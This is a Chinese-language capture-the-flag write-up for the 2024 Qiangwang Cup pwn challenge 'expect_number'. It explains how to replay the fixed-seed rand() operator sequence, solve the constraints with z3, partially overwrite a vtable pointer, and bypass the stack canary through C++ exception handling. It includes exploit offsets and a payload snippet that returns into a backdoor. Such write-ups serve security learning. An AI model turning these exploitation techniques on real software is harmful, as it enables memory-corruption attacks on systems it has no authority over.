---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: expect_number
方向: Pwn
来源: https://github.com/CTF-Archives/2024-qwbs8, https://cn-sec.com/archives/3363093.html, https://blog.wm-team.cn/index.php/archives/85, https://blog.xmcve.com/2024/11/04/强网杯2024-Writeup, https://xz.aliyun.com/news/15636, https://blog.s1um4i.com/2024-QWBCTF
抓取时间: 2026-12-13
完整度: 完整
---

# expect_number（Pwn · 强网杯 2024 初赛）

## 题面

> 积小成多。看看你能用0，1，2构造出那些数字呢？

## 分析

题目是「用 0/1/2 构造数字」的算术游戏：程序用 `srand(1)` **固定种子**生成 289 项运算符，每次运算的变量取值在 `{0,1,2}` 内，共 288 次运算，要求结果符合题面条件。

因为种子固定，可以**本地复现整个运算序列**，把 288 次运算列成 288 元一次方程组，用 **z3** 求解（可分 `1-100`、`101-220`、`221-277` 三段解，缩短求解时间）。

拿到正确输入后的真正利用：

1. 读入数字的地方存在溢出，可以写到 `0x5520`——那是原本指向 `goodbye` 的**虚表**；
2. 只改一个字节（partial overwrite）把它改成 `0x60`，即可命中**后门**；用 z3 求前 277 次运算的结果为 `0x60`；
3. 之后借 **C++ 异常处理机制**绕过 canary，把返回地址覆盖到后门。

关键偏移：`pie = recvuntil(b'0012100111')` 后 `u64(recv(6)) - 0x4c60`；`bss = pie + 0x5040 + 0x800`；`backdoor = pie + 0x253D`；最终 `payload = b'a'*0x20 + p64(bss) + p64(pie + 0x251a)`。

> 注：原题代码里有 `system("cat gift")`，但远程环境实际没有 `gift` 文件，不能靠它直接拿 flag。

## 复现运算符序列（x86 glibc rand）

```
from ctypes import CDLL

LIBC = CDLL("libc.so.6")
seed = LIBC.time(0)
LIBC.srand(1)
list = []
op = []
for i in range(289):
    tmp = LIBC.rand() % 4 + 1
    list.append(tmp)
    if tmp == 1:
        op.append("+")
    elif tmp == 2:
        op.append("-")
    elif tmp == 3:
        op.append("*")
    elif tmp == 4:
        op.append("/")

print(op)
```


`tmp = 1/2/3/4` 依次对应 `+ - * /`。


## z3 求解

```
from z3 import Int, Solver, Or, sat
```


求解时把 288 个变量声明为 `Int`，约束在 `Or(x==0, x==1, x==2)`，再按生成顺序施加 289 个运算符。


## 后门与栈溢出

```python
# pie leak
p.recvuntil(b'0012100111')
pie = u64(p.recv(6).ljust(8, b'\x00')) - 0x4c60
bss = pie + 0x5040 + 0x800
backdoor = pie + 0x253D

payload = b'a'*0x20 + p64(bss) + p64(pie + 0x251a)
```

## flag

公开题解中未见 flag 明文。
